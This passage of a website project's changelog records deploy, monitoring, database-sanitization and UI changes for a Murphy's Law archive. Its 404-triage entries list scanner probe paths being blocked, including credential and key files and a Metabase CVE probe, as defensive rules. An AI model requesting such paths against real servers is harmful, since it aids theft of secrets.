  `/var/tmp/murphys-deploy-finished`. `health-monitor.sh` skips its run while the marker is live, checks it again before
  each retry and after the last attempt, and does not count a failure from a run that a deploy overlapped (a finish time in the future, from a clock that went back, is not trusted). A marker that
  is a symlink, malformed, in the future, 15 minutes old or more, or whose process is gone is logged, removed and
  ignored, so a killed deploy cannot silence the monitor. `deploy.yml` also gets a `concurrency` group so two deploys
  never share the marker. `npm run deploy` and manual restarts write no marker. Tests: `monitoring-scripts.test.ts`
  (fresh marker, the 899 and 900 second boundary, seven unusable markers, a symlink, a marker appearing during retries
  for a 502 and for a check that could not run, a deploy that ended mid-run) and `scripts/deploy-workflow.test.ts` (the
  paths agree, the block's behavior, the concurrency group). `deploy.yml`'s concurrency group is on the job, where the permissions test expects the top of the file. Backend bumped to `2.3.106`; root to `2.6.273`.
- The health monitor now looks again, twice and 45 seconds apart, when the API answers 502, 503 or 504, before it
  counts that as an outage and emails "Health Check Failed (1/3)". What was wrong: the 2026-11-13 20:55 UTC mail
  (`API returned status 502`) was a deploy restarting the API. The deploy of 20:52 UTC ran until about 20:55:25, the
  5-minute monitor run at 20:55:05 hit the gap between `pm2 delete all` and `pm2 start`, and nginx logged
  `connect() failed (111: Connection refused)` to `127.0.0.1:8787` at that second. The site was healthy again right
  after and the server had been up for almost 11 hours. The earlier retry only covered a check that could not run;
  this one covers a check that ran and saw the restart. Both share the same two retries, so the worst case stays under
  the lock timeout. Any other failure (a 500, a timeout, a failed frontend check) is still counted at once, and an API
  that is still down after the retries is counted and mailed as before. `monitoring-scripts.test.ts` covers a 502,
  503 and 504 that recover, one that persists, and a 500 that is not retried. Backend bumped to `2.3.103`; root to
  `2.6.269`.
- The backend no longer sends Sentry events from local development or tests (issue #359). What was wrong: `initSentry`
  initialised Sentry whenever `SENTRY_DSN` was set, so a developer machine whose root `.env` carried the production DSN
  reported its own crashes as real errors (a fatal `EADDRINUSE` from a local run paged the team). It now returns early
  unless `NODE_ENV` is `production`, which production sets in `backend/.env`; the web bundle was already guarded the
  same way. The `NODE_ENV || 'development'` fallback and its `v8 ignore` block are gone, since only production reaches
  `Sentry.init`. `.env.example` says the backend reports only in production, and the `initSentry` tests cover the
  production and non-production branches. Backend bumped to `2.3.102`, root to `2.6.268`.

### Added

- The backend now names its Sentry release (issue #360). What was missing: the web bundle sets `release` from
  `VITE_APP_VERSION` (the commit SHA) and uploads its source maps to it, but `initSentry` set none, so an API error
  could only be resolved outright (no "resolve in next release"), and Sentry could not say which deploy introduced or
  reopened it. `initSentry` now passes `release` from `SENTRY_RELEASE` (trimmed; unset or blank leaves it undefined),
  and `deploy.yml` writes `SENTRY_RELEASE=${{ github.sha }}` into the backend `.env` beside `SENTRY_DSN`: the name the
  web build gets from `resolveAppRelease` when `VITE_APP_VERSION` is the SHA, so web and API releases line up. Tests
  cover a set, a blank and an unset variable, and that the deploy writes it and uses the same name as the web build.
  Not done: creating the release and associating commits from the deploy (suspect commits), which needs a Sentry
  step with `sentry-cli`. Backend bumped to `2.3.103`, root to `2.6.269`.

- A "Crane's Law: No Free Lunch" article at `/cranes-law`, for readers who search for Crane's law. Crane's law is the name
  Arthur Bloch's 1977 Murphy's Law collection gives to "there is no such thing as a free lunch", and the archive already
  had it as a bare law page. The article explains the saying, the saloon free lunch behind it and how it spread, and
  gives the history of the name as far as its sources go: it was in print as "Crane's Law" by 1969, but none of the
  sources say who Crane was, so the page says that instead of guessing. Where Wikipedia and Quote Investigator disagree
  about the first appearance of the saying, the page says so. It is prerendered and in the sitemap like the other
  articles, with one shared title and meta description for the prerendered page and the app, links into Murphy's
  original laws, and the law page for Crane's law now leads its links with the article. Web bumped to `3.4.115`, iOS to
  `1.2.14` (build 30), Android to `1.2.14` (code 21), root to `2.6.227`.

### Changed

- The "Related Laws" list on a law page no longer shows the same three newest laws on every page of a category, or
  corollaries of unrelated laws. `GET /api/v1/laws/{id}/related` still ranks by votes, but it no longer returns
  corollaries of published laws (a law page already lists its own), and laws with the same score and upvotes, which is
  nearly all of them, are now ordered by a fixed pattern that depends on the current law's id. Each page gets its own
  mix, and the mix stays the same until votes or the published laws change. A corollary whose parent law is not
  published still counts as an ordinary law, as in the law list. The prerendered pages leave corollaries out of their
  related links too, so a corollary does not show up before the page loads and then disappear. Backend bumped to
  `2.3.84`, web to `3.4.107`, root to `2.6.216`.
- On screens narrower than 600px, the Sod's Law Calculator keeps a compact score pinned to the bottom of the screen
  while the sliders are in view, so visitors see the score change as they move a slider instead of scrolling down to
  it. The pinned score is a labelled group (named after the "Probability of Things Going Wrong:" heading), a slider that
  takes focus scrolls into view above it instead of under it, it keeps clear of the home indicator on phones with
  one, and in high-contrast mode it gets a solid top edge and no shadow. The compact 30px score now also applies while
  the score sits in the page on a phone, not only while it is pinned. The "sample score" note stays out of the pinned bar
  on a phone, and the slider scroll margins are scoped to each calculator so the Buttered Toast rule no longer overrides
  the taller Sod's Law one. Also restores the 100% web coverage gate and the Buttered Toast phone tests, which were red on
  main: a test now covers a home search submitted without the shared search flow, and the toast pinned-bar tests scroll
  the sliders into view first, since a sticky bar only reaches the bottom edge once its card is on screen. Web bumped to
  `3.4.101`; root to `2.6.205`.
- The Sod's Law calculator's share buttons now sit directly under the score, headed "Share This Score", instead of in a
  separate "Share Your Results" card below it, so sharing stays next to each new result. The heading uses the shared `section-title` style, and the gap below the
  share buttons is wider so the "Copied!" message no longer touches the Related Scenarios card. Web bumped to `3.4.98`;
  root to `2.6.202`.
- The Sod's Law Calculator now labels the score shown on first load as a sample from the default settings and asks
  visitors to move the sliders to score their own task. The note hides after the first slider move and does not show
  when the page opens from a shared link that carries at least one valid setting (a link with only invalid values keeps
  it). The note is styled as small semibold text under the score. Web bumped to `3.4.97`; root to `2.6.201`.
- A search from the home or header search box now lands on its results on the Browse page: the page scrolls past the
  intro and Advanced Search form to the results card (or its empty state) and moves focus to the card title. The card
  is titled "Search Results" while a search or filter is active, and "All Laws" otherwise. The scroll also happens
  when the search fails to load (it lands on the Try Again message), leaves room for the header only while the header is
  pinned (it scrolls away with the page on the legacy display), and is skipped when the Browse page was replaced while
  the search loaded or the visitor has already scrolled. Web bumped to `3.4.95`; root to `2.6.199`.
- The Buttered Toast calculator now keeps a prompt to move a slider beside the default result until the visitor
  adjusts one, instead of losing its only invitation when the default result is calculated on load.
  Visitors who arrive from a shared link see "Move any slider above to see how the odds change." instead, since the
  shared result is not a starting point. Web bumped to `3.4.89`; root to `2.6.193`.
- "Submit a Law" in the Browse empty state now carries the words of the search that found nothing to the submit page
  (`/submit?text=...`), which prefills the Law Text box and runs the duplicate check on them. The text is removed from the address once the
  form has read it, so a reload or a return to the page starts from an empty form, and the check on text the visitor did
  not type is not reported to analytics. Web bumped to `3.4.81`; root to `2.6.185`.
- The Real-Life Examples hub now invites readers to submit their own law while they read, not only after the article:
  a "Submit your own" button ends the button row under the title and a prompt sits right before the example stories.
  The article button row's accessible name is now "Explore and contribute". Web bumped to `3.4.78`; root to `2.6.182`.
- The Submit a Law form now starts with the required Law Text box; the Law Title field follows it and its label reads
  "Law Title (optional)".
- The "Submit your own" button after an article (including the Real-Life Examples hub) now sits on its own below the
  featured-laws card instead of in that card's footer, so it still shows when the featured laws fail to load or the
  category has none. The static build renders it the same way. Web bumped to `3.4.79`; root to `2.6.183`.
- The Submit a Law form (`SubmitLawSection`) accepts an optional starting text and category slug, so a page that sends
  a visitor to it, such as a search that found nothing, can hand off what they were looking for instead of an empty
  form. The text fills the Law Text box (trimmed, at most 1000 characters) without showing the short-text error, and
  the category is preselected; a category the visitor has already chosen is kept when fresh categories load. Web bumped
  to `3.4.80`; root to `2.6.184`.
- Category pages now send the Pendo `search_result_opened` event when a visitor opens a law from the category list,
  as Browse does: card clicks, law-text link clicks and keyboard opens each report `open_method`, the law's rank,
  page, result count and category, with `search_surface` set to `category_detail`.
  A card click also sends the `archive.result_open` product event (`surface: category_detail`), as Browse does; the
  other open methods stay Pendo-only. Web bumped to `3.4.88`; root to `2.6.192`.
- The Buttered Toast formula no longer shrinks to unreadably small text on phones. On screens wider than 768px it still
  scales down to fit its box but never below the phone formula size (`--text-2xl`); at 768px and below it uses the shared
  responsive formula sizes (36px, then 24px at 480px and below) and scrolls sideways inside its own box instead. The
  formula box is now announced as a labelled group. Web bumped to `3.4.87`; root to `2.6.191`.
- The Buttered Toast calculator no longer opens with its formula: the sliders come first, and the formula now sits
  directly below the probability result, ahead of the Share Your Results card. Web bumped to `3.4.85`; root to `2.6.189`.
- When a Browse search finds nothing, the empty state now has a "Clear filters" button beside "Submit a Law". It does
  the same thing as the search panel's Clear button, so visitors can widen the search right where the message is. The
  button only appears when a filter is active. Pressing it moves keyboard focus to the Search box so it is not lost
  when the list redraws, and clearing no longer records an `archive.search` event. Web bumped to `3.4.84`; root to
  `2.6.188`.
- Law text on law cards (category lists, browse, home and related laws) now carries a thin, always-visible underline
  in a solid colour that meets 3:1 contrast in both themes, so visitors on touch screens, who never see the hover
  state, can tell a law opens. The static build's law cards carry the same underline from first paint. Hover and
  keyboard focus darken the underline as before. Web bumped to `3.4.93`; root to `2.6.197`.
- On phones (narrower than 600px), the Buttered Toast calculator's probability now stays pinned to the bottom of the
  screen as a compact bar while the sliders are in view, so each slider move shows its effect without scrolling down
  to the result. The bar is named by its heading for screen readers, has a top edge (a solid one in high-contrast and
  forced-colors modes), reserves less room for the back-to-top button, and a focused slider is scrolled clear of it.
  Until the first slider move, the starting-point hint takes its own full-width row inside the bar. Web bumped to
  `3.4.92`; root to `2.6.196`.
- Law cards on a category page now end with a small link that says what opening the law adds beyond the card: "Read
  the full law", or "See the law this corollary belongs to" for a corollary. The link is a 44 px tall target, uses the
  link colors and is hidden when printing. Opens from it are reported to Pendo with `open_method: 'law_page_cue'`, apart
  from title links. Other law lists are unchanged. Web bumped to `3.4.91`; root to `2.6.195`.
- On a category page, the "Explore nearby" links now follow the law list and its pagination instead of sitting above
  the sort control, so the laws are the first next step. The static build now renders the links after the pre-rendered law cards too, so
  first paint matches, and the links have top spacing under the pagination. Web bumped to `3.4.90`; root to `2.6.194`.

### Added

- The Buttered Toast calculator now sends a `calculator_viewed` Pendo event with the result shown on load (the default
  result, or the shared one when the page opens from a shared link). `calculator_used` still fires only after a slider
  moves, so visitors who only read the first result now show up in the calculator funnel. Its tests pin the reported
  result and risk level for the default, shared and invalid-link cases. Web bumped to `3.4.104`; root to `2.6.210`.
- Submitters can add corollaries when they submit a law, and the moderation queue treats a law and its corollaries as
  one submission. `POST /api/v1/laws` accepts an optional `corollaries` list (at most 5; each `text` 10-1000
  characters, optional `title` up to 200; no repeats of each other or the law text; the body is capped at 32 KB, 413
  above it) and answers 201 with the created `corollaries`. They are created in review in the same transaction as the
  law, share its category and are credited by name only: the email stays on the law, so only the law is thanked. The
  moderator's new-submission email lists them, and the thank-you sent on approval lists the ones that went live. In
  `GET /api/v1/admin/laws` a corollary whose law is in the same filtered set is no longer a card of its own: it is
  attached to the law as `children` (any status), searching a corollary's text returns the law, and the list total never
  counts a nested corollary: the "In review" badge matches it, while the Published and Rejected badges still count rows. The moderation page shows
  the corollaries nested under the law as editable rows with "Reject this corollary", and the buttons read "Approve
  all N" and "Reject all"; corollary edits are saved first, then the law, and the existing status cascade publishes or
  rejects the rest. The submit form gains an optional Corollaries group (up to five boxes with a counter, a
  "Submit law with N corollaries" button, and a hint that moves corollary-labeled bullets typed into the law text into
  boxes), and the corollaries section of a law page links to it ("Corollaries are added when you submit a law"; it opens the form for a new law, not an existing one, and the form says corollaries cannot yet be added to a published law). The SDK `submitLaw`
  accepts `corollaries`, the CLI `submit` takes a repeatable `--corollary`, and the MCP `submit_law` tool takes
  `corollaries`. The design contract gains `corollary-fieldset` and `corollary-field`. Backend bumped to `2.3.78`; web to
  `3.4.73`; SDK to `0.2.3`; CLI to `0.2.0`; MCP to `1.3.0`; root to `2.6.175`.
- Corollaries on the law page. `GET /api/v1/laws/:id` now returns `corollaries` (published children of a published
  parent, in the order they were linked, with vote counts) and `corollary_of` (the published parent, or null); list rows
  carry `corollary_of_id`, and `exclude_corollaries` uses the same published-parent rule, so a corollary whose parent
  is not published stays listed as an ordinary law. A parent's page shows a Corollaries section above Related laws
  (linked title, text and vote buttons, or plain counts on the static site; no extra request); a corollary's page shows a "Corollary of" banner and a
  breadcrumb through its parent. A corollary titled just "Corollary" is named from its text in the cards, the banner
  and the breadcrumb (the page H1 is unchanged, so the "Law Page H1 for Generic Titles" item stays open). The static
  site renders both into the HTML from the law list, with no extra requests and no new structured data. The design
  contract gains `corollary-list`, `corollary-card` and `parent-banner`. The SDK `Law` type, the MCP `get_law` tool
  and the CLI `get` command show corollaries. Also fixes two web bugs the new cards exposed: a click on the thumb icon
  inside a vote button was ignored (the icon is an SVG, which the handler skipped), and the law page's own
  `[data-nav]` handler navigated a second time, without the id, after a breadcrumb link. Backend bumped to `2.3.77`; web to `3.4.72`; SDK to `0.2.2`;
  CLI to `0.1.3`; MCP to `1.2.6`; root to `2.6.174`.
- Admins can split corollaries out of a submitted law on the moderation page. A law in review whose text is a
  sentence followed by bullets shows a banner and a "Review split" button; the inline review lists each bullet
  (labeled ones start as "Corollary", unlabeled ones as "Keep in parent text"), recomposes the parent text live,
  allows at most five corollaries and approves them in one step. New `POST /api/v1/admin/laws/:id/split` publishes the
  parent and creates the corollaries as published laws in one transaction (guarded by `updated_at`, 409 when stale;
  categories copied; children are credited by name only; one thank-you, for the parent). `GET /api/v1/admin/laws`
  adds `corollary_candidates` to such laws. A parent's status change now carries to its corollaries (leaving
  published moves published corollaries along, approving publishes in-review ones, rejecting rejects them), and a
  corollary cannot be published while its law is not. A law that already has corollaries is not offered the split, and
  a page that is out of date gets a 409 so it reloads. Saving an edit to a law in review returns fresh
  `corollary_candidates`, so "Review split" appears (or goes) without a reload, and the review lists every problem with a
  split instead of only the first. Backend bumped to `2.3.76`; root to `2.6.173`.
- Foundation for first-class corollaries (no visible change yet). A corollary is a law row linked to its parent
  through `law_relations` (child is `from_law_id`, parent is `to_law_id`, type `COROLLARY_OF`).
  `shared/modules/corollary-parser.ts` finds bulleted corollaries in a law's text (markers `•`, `-`, `*`, `–`,
  `1.`, `1)`; wrapped lines join the bullet above) and exports the shared limits (at most 5 per parent, text 10-1000
  characters, title 200). Migration `023` adds two non-unique indexes on `law_relations`. `law-relations.service.ts`
  adds `createCorollaryChildren` (atomic; copies the categories the caller passes; name-only attribution, never an
  email), `getCorollaries` and `getCorollaryOf` (published on both ends), `isChild`, `hasCorollaries` and
  `linkCorollary` (no duplicate relation; one level, one parent, at most 5 per parent). Backend bumped to `2.3.73`;
  root to `2.6.170`.
- A `triage-404s` skill (`.claude/skills/triage-404s/SKILL.md`) for the daily report's 404 list. It checks each
  path against the repo and the server logs (read-only, with reported strings quoted as untrusted data), picks
  one verdict per path (already handled, notify about an image, redirect, ignore, fix link or create content,
  block as scanner, or needs a human), and opens one draft PR per run, only when something needs changing. Redirects are written for the path
  without its query string, and a report row missing from the list is looked up in the logs.

### Changed

- The Submit a Law page puts the cursor in the Law Text box when it opens, so visitors can start writing without
  hunting for it. It does this only with a mouse or trackpad (no on-screen keyboard pops up over the guidance) and only
  when the box is already fully on screen, so the page does not scroll and the guidance above stays in view. Web bumped
  to `3.4.77`; root to `2.6.181`.
- The Submit a Law guidance now opens with "Start writing right away" instead of telling visitors to search first, since
  the form has no search control and already lists possible duplicates as they type. Web bumped to `3.4.75`; root to
  `2.6.179`.
- The Submit a Law form now comes straight after the section header. The review notice, writing tips and good-law
  examples moved from above the form into a collapsed "Tips for a good law" disclosure under the Law Text box, so the
  box is no longer pushed below the fold on small screens. The disclosure's summary is a 44 px tap target with hover and
  focus styles, built from design tokens only. Web bumped to `3.4.76`; root to `2.6.180`.
- The `triage-404s` skill now opens its pull request ready for review instead of as a draft, as the other pull
  requests in this repository are. No version bump: it is documentation only.
- `/sitemap.gz` now redirects to `/sitemap.xml` instead of being dropped. Search Console still held a 2006 sitemap
  submission at that path, and the scanner map matched `.gz` and answered `444` with no response, so Search Console
  reported "Couldn't fetch" and every retry counted as a fail2ban strike. Only `/sitemap.gz` (with or without a query
  string) is exempt from the `.gz` scanner pattern; other `.gz` paths (`/backup.gz`, `/old/sitemap.gz`) are still dropped. Root bumped to `2.6.168`.
- The admin moderation page (`/admin`) now shows the site's favicon and touch icon. It declares the icons explicitly,
  and its Content-Security-Policy allows images from its own origin (`img-src 'self'`), which it blocked before
  because the policy started from `default-src 'none'`.
- The admin moderation page (`/admin`) now looks like the main site: the sticky header with the brand badge (linking to
  the archive), the site's cards for sign-in and for each law (pill and details in the header, fields in the body,
  Approve, Reject, Move to review and Save edits in the footer), outline and filled buttons with hover, pressed, focus
  and disabled states, a message-style status notice, the same elevation in dark mode, and outline buttons with the site's dark-mode fill and borders. The brand badge links to the archive and the
  page heading stays a plain heading, outside that link. Only canonical tokens from
  `web/styles/partials/variables.css` are used; `tests/admin-ui-tokens.test.ts` still checks they match.
- A migration that fails now stops where it fails and is rolled back. `backend/scripts/migration-runner.ts`
  starts the `sqlite3` CLI with `-bail`, so the first failing statement stops the run; before, the CLI carried on
  after an error, through the file's closing `COMMIT`, and only then did the script report it, so a migration
  could be half applied. A file that starts with its own `BEGIN` keeps its transaction and must end with one
  `COMMIT`; any other file is wrapped in a transaction by the runner and must not `COMMIT` or `ROLLBACK`. The
  row in `schema_migrations` is written in the same transaction as the migration, so a migration is applied and
  recorded, or neither. A file that breaks those rules is refused before that migration runs. The command exits
  non-zero with a message naming the migration and quoting sqlite3's error and, when sqlite3 reports a line, the
  failing statement; later migrations are not tried. In the deploy, `npm run migrate` runs under `set -e`, so a failed migration stops the deploy before the
  services restart; the build step migrates the database copy first, so it fails earlier still, before anything
  is uploaded. `migrate()` takes an optional migrations folder (for tests). `MURPHYS_DB_PATH` is unchanged.
  `shared/docs/DATABASE_MIGRATIONS.md` describes the behaviour; the matching `TODO.md` entry is removed. Backend bumped to `2.3.72`; root to `2.6.167`.
- The production deploy prerenders the site from a sanitized, freshly migrated COPY of the production database,
  taken at build time. The copy is never committed, never uploaded and never kept as an artifact. This fixes the
  deadlock where the build ran before the server migrated: a data fix such as migration 022 could not reach
  production because the build failed on the rows it was meant to clean, so every deploy on `main` stopped at
  "Build project".
  - `.github/workflows/deploy.yml`: a new step before the build streams `backend/scripts/sanitize-db-copy.sh` to the server over
    the SSH access the deploy already uses (the server still runs the previous release, so the script cannot be
    uploaded first). On the server it takes a consistent `sqlite3 .backup` of the live database (safe while the API
    writes, WAL included) into a private temp directory, sanitizes that copy, writes it to stdout and deletes the
    directory. The runner verifies it again (nothing outside the allowlist has rows, no contact value, no voter
    identifier, `integrity_check`, at least one published law), then `npm run build:web` migrates the copy with this
    release's migrations (the ones the deploy runs on the server afterwards), starts the local API on it and
    prerenders from `http://127.0.0.1:8787`. A step right after the build with `if: always()` deletes the copy and the key file. Any
    failure before the upload stops the deploy: there is no fallback to the archive or to a stale site, and nothing
    between the fetch and the upload has `continue-on-error`. The key is read from the environment into a `0600`
    file in `$RUNNER_TEMP` (never into the script text or the log) and removed as soon as the copy is fetched; the
    host key is pinned when the optional `SERVER_HOST_KEY` secret is set (`ssh-keyscan -t ed25519 <host>`); without it ssh trusts whatever key it sees first (an empty per-run `known_hosts`), with a warning, and the upload and deploy actions do not check it either.
  - Sanitizing is an allowlist: only `laws`, `categories`, `law_categories`, `attributions`, `law_relations`,
    `votes`, `law_of_the_day_history`, `law_annotations`, `schema_migrations` and the `laws_fts` search index keep
    rows. Every other table (today `email_subscriptions`, `push_subscriptions` and
    `facebook_data_deletion_requests`, tomorrow whatever is added) keeps its definition, so the migrations still
    apply, but loses all rows. In the kept tables, only published laws stay (migration 022 parks the laws it cannot
    clean in `in_review`, with the address still in them); `laws.raw_markdown`, `laws.admin_notes`,
    `laws.approval_email_sent_at`, `attributions.contact_value` (blanked to `''`) and `attributions.source_fragment`
    are blanked, and `votes.voter_identifier` becomes `'v' || id`, so vote counts, the
    `(law_id, voter_identifier)` unique index and score ordering are unchanged. Law titles and text, attribution
    names and notes are public today and are left as they are, so migration 022 and the build see exactly what
    production serves (the copy on the runner is deleted at the end of the job). The copy leaves WAL mode before
    anything is changed, `secure_delete` is on, the search index is rebuilt and the file is `VACUUM`ed, so no
    deleted row survives in a free page or a `-wal` file. The script is idempotent, needs only the `sqlite3`
    CLI, prints only status lines and never a row, and also runs locally (`sanitize`, `verify` and `export` modes). The planner statistics tables
    (`sqlite_stat1/3/4`) are emptied too: with STAT4 they hold sampled index keys, voter identifiers among them. A column
    that a migration of the same deploy adds does not exist on the server yet and is skipped.
  - `backend/scripts/migrate.ts` and the API (`npm --prefix backend start`) read the SQLite path from the new
    `MURPHYS_DB_PATH` variable when it is set and not blank, and use `backend/murphys.db` otherwise, so production
    does not change. A path that names a missing, empty or non-file target is an error, because SQLite would create
    a database there and the migrations would seed it with about a hundred laws. The migration logic moved to
    `backend/scripts/migration-runner.ts` (exported `migrate(dbPath)`), and `migrate.ts` is a plain entry point that
    always runs it (no "run as main" check, which could turn another way of calling it into a silent no-op).
    `scripts/build-web-with-local-api.mjs` migrates that file instead of building the archive when the variable is
    set; pull-request CI (`web-ci.yml`) leaves it unset and keeps its seeded archive build.
  - The `seeded_build` option of the manual run is removed. If the server cannot be reached the deploy cannot
    upload or migrate either, and a build from the archive describes the wrong laws.
  - Tests: `backend/tests/scripts/sanitize-db-copy.test.ts` builds a fixture with extra personal-data tables, an
    unknown future table, an unpublished law with an address, votes, subscriptions and a WAL file, exports through
    the real script (also streamed to `bash -s`), and asserts that no personal value appears anywhere in the raw
    bytes of the copy, that vote counts and the unique index survive, that the copy migrates and serves the API
    through `MURPHYS_DB_PATH`, that migrating the sanitized copy gives the same public data as migrating the unsanitized
    backup, that a sentinel written into every text column of several historical schemas survives only in reviewed
    columns, that every column of a kept table is blanked or reviewed as safe, that each `verify` violation is rejected
    with its own message, and that no scratch directory is left behind. `scripts/build-web-with-local-api.test.ts` runs
    the build script with a stand-in `npm` (archive build, database copy, relative path, failing migration, a blank,
    missing, empty or directory path, a busy port).
    `scripts/deploy-workflow.test.ts` runs the fetch step with a stand-in `ssh` (success, pinned host key, unreachable server, a shell that prints first,
    empty answer, unsanitized copy, missing secret). A dry run of the whole build path on a 2025 snapshot (migration
    009) prerendered 2,466 law pages.
  - `backend/murphys-production.db` is no longer tracked (`git rm --cached`; it was already in `.gitignore`). It was
    committed once, on 2025-11-16, and the repository is public: the file is still in the history, with 1,229
    email addresses in `attributions.contact_value` and the vote identifiers. Removing it from the history needs a
    history rewrite and a force-push, which is the owner's decision and has not been done.
  Backend bumped to `2.3.68`; root to `2.6.163`.
- `TODO.md` now lists open work only. The finished and cancelled entries, and the "Implemented from Reviews" and
  "Completed" sections, are gone, along with the sections they left empty. What shipped is recorded here.
- `AGENTS.md` now tells agents to open pull requests ready for review instead of as drafts, which is how this
  repository's pull requests have been opened. No version bump: it is documentation only.

### Fixed

- Daily 404 report of 13 November 2026 (99 requests from midnight to about 05:00 UTC): more scanner probes are dropped
  and `/law` is redirected. Dropped (`444`, logged to `scanner.log`): the Nmap Scripting Engine (by user agent: it asked
  for `/nmaplowercheck…`, `/HNAP1`, `/evox/about` and `POST /sdk`, and `/sdk` itself is not blocked), a sweep of
  framework debug and secret files from `34.79.37.102` and others (`/_debugbar/open`, `/_ignition/health-check`,
  `/debug/default/toolbar`, `/telescope/requests`, `/elmah.axd`, `/trace.axd`, `/app/etc/local.xml`, `/Vagrantfile`,
  `/GoogleService-Info.plist`, `/metrics`, `/nginx_status`, `/json/version`, about 30 key, token and cloud-credential
  files such as `/key.pem`, `/id_rsa`, `/aws.json`, `/firebase.json`, `/serviceAccountKey.json`, `/config/mongoid.yml`),
  and DNS-over-HTTPS resolver probes from `43.173.75.80` (`/dns-query`, `/doh`, `/resolve`). The names that are generic
  (`/metrics`, `/auth.json`, `/now.json`, `/resolve` and the like) match only as a whole root path, so `/api/v1/metrics`,
  `/auth.md` and a search such as `/browse?q=metrics` still pass; the extension list gains `axd|pem|key|conf|plist`.
  `/law` now redirects to `/browse` (Tor exits, Googlebot and a domain-list bot asked for it; the breadcrumb puts
  Browse above a law). Left alone on purpose: our own post-deploy smoke test (`/definitely-not-a-real-page`, 7
  requests from `node`, expected to be a 404), the AgentDrivesAgent readiness crawler (`/auth.md`, `/SKILL.md`, `/mcp`,
  `/signup`, `/pricing`, `/.well-known/agent-card.json`, the OAuth and skills discovery files; no MCP, agent or OAuth
  endpoint exists, and the test keeps them out of the scanner map so they stay plain 404s), CensysInspect's random-token canaries, `/write-for-us` and
  `/contribute`, and a single `/subscription`. Not fixed here: `/api/v1/laws/1719` and `/848` return 404 because those
  laws are not published, but their old prerendered pages (9 November) are still served with 200 from the deploy
  staging copy, which the deploy never prunes.
  Web bumped to `3.4.127`; root to `2.6.257`.
- Sentry no longer reports `Can only call Window.setInterval on instances of Window` (JAVASCRIPT-1B), seen once from
  Mobile Safari on an iPad. Every frame was in `av-eu1.startpage.com/__av/...`, Startpage's anonymous-view proxy, which
  re-serves our Google tag script from its own origin with a rewritten `window`; the error is thrown by that copy, not by
  our code. `startpage.com` and its subdomains join the Sentry `denyUrls` (kept in `sentry-ignore-patterns.ts` as
  `SENTRY_DENIED_URLS` so a test covers them), so errors whose throwing frame is a Startpage URL are dropped. A message
  filter was avoided on purpose: it would also hide the same error if our own bundle ever threw it.
  Web bumped to `3.4.105`; root to `2.6.212`.
- Daily 404 report of 12 November 2026 (38 requests so far that day): more scanner probes are dropped and two crawler
  typos are redirected. Dropped (`444`, logged to `scanner.log`): one spoofed-Googlebot sweep of build and secret files
  (`/Gemfile`, `/Gemfile.lock`, `/yarn.lock`, `/Jenkinsfile`, `/app.json`, `/database.yml`, `/local.py`,
  `/local_settings.py`, `/config.py`, `/secrets.py`, `/credentials.py`, `/config/credentials.yml.enc`,
  `/config/master.key`, `/config/environment.rb`, and a bare `/env` and `/env.txt`; the same names came from 8 to 12
  addresses since 29 October), Microsoft Remote Desktop Web Access (`/RDWeb`, 21 requests from 7 addresses) and the Metabase
  setup-token probe `/api/session/properties` (CVE-2023-38646, 8 addresses). Each pattern is anchored to the path, so a
  search such as `/browse?q=config.py` still passes, and the agent map is unchanged, so the Googlebot user agent itself
  is never blocked, only these paths (the sweep's Googlebot is spoofed: its address has no reverse DNS). `/browse)` and `/categories)` now
  redirect to `/browse` and `/categories`: `llms.txt` links them as markdown, and crawlers that keep the closing
  parenthesis asked for the wrong URL. Left alone: `/app-ads.txt` (the apps show no ads), `/pendo.js`, the random-token
  canaries `/envcheck-8fd5d32d5a7b.html`, `/uczhdksmg7` and `/e8ssw0odzmq` (Censys sent two of them), the stale
  `/assets/assets/tex-chtml-*.js` (nothing in the current source loads MathJax, so no redirect target exists), a one-address
  burst of stager-style paths (`/WuEL`, `/SiteLoader` and others). `/img/art.com_logo.gif`, the art.com logo that the
  old site's pages and Facebook's link crawler still ask for, is restored in `web/public/img` (a 117x28 GIF, checked by
  the legacy-image test) instead of answering 404.
  Web bumped to `3.4.103`; root to `2.6.209`.
- Submitting the home page "Search the Archive" box with nothing typed now opens Browse All Laws instead of quietly
  re-rendering the home page. The `archive.search` event for a blank submit reports `result: 'blank'`, so it can be told
  apart from the Browse All Laws link (`result: 'browse'`). Web bumped to `3.4.96`; root to `2.6.200`.
- A law page opened from a link no longer swaps the law it arrived with for an error screen when the law request fails
  for a reason other than the law being missing (a refused request, a server error, a timeout or a network failure).
  The router now hands the prerendered page to the first view, which shows the prerendered law at once instead of a
  spinner while the request runs. If the request fails, the law stays on screen under an alert saying some features
  couldn't load, with a Try Again button. Try Again is disabled while the retry runs, the law stays visible, and focus
  returns to the button when the retry fails again. A missing law (the API answers 404, or the ID can't name a law)
  still shows "Law Not Found", and only a 404 marks the page `noindex`; a failure that keeps the prerendered law leaves
  robots at `index, follow`. The Try Again button carries no `aria-label` that differs from its visible text. The
  `law_not_found` event gains `showed_prerendered_law: true`, set only when the fallback keeps the prerendered law on
  screen. Web bumped to `3.4.94`; root to `2.6.198`.
- Opening a shared Sod's Law Calculator link now shows the score and message for the shared slider values right away,
  instead of the default result until a slider moves. The sliders also announce the shared values to screen readers
  (`aria-valuenow` and `aria-valuetext` were left at the template default), and the share text and link match the
  score on screen. Web bumped to `3.4.86`; root to `2.6.190`.
- The law page shows "Law Not Found" only when the law is missing (the API answers 404, or the ID can't name a law).
  A forbidden answer, a server error, a network error or a timeout now shows "We couldn't load this law" with Try Again
  as the main action, instead of saying the law doesn't exist or may have been removed. The load-failure card is an
  alert, its heading accents the first word like the other headings, and after a retry that fails again focus moves to the
  new Try Again button instead of dropping to the page. The Try Again button no longer carries an `aria-label` that
  differs from its visible text, in either state. Analytics are unchanged: a load failure still sends the
  `law_not_found` event, told apart from a missing law only by its `failure_reason` (`http_error`, `server_error`,
  `network`, `timeout`, `invalid_response` or `unknown`, against `not_found`, `missing_id` or `invalid_id`).
  Web bumped to `3.4.83`; root to `2.6.187`.
- A category search that finds nothing no longer says no laws have been submitted for the category yet. It now says
  nothing in the category matches the search, offers a "Clear search" button that resets the search form and shows the
  category's laws again, and its submit button reads "Submit a Law", the same as Browse. Clearing the search moves
  keyboard focus to the search form's keyword input so focus is not lost when the list re-renders. Web bumped to
  `3.4.81`; root to `2.6.185`.
- Daily 404 report of 11 November 2026 (47 requests that day): the production bundles no longer link to source maps that do not
  exist, more scanner probes are dropped, and the sized Apple icons are redirected. Every JS file the build emitted ended in
  `//# sourceMappingURL=...`, but the Sentry upload deletes the maps from `dist`, so crawlers and scrapers that follow the
  comment got a 404 (about 260 requests from 67 addresses in the previous two weeks, the largest group in the log); the build now
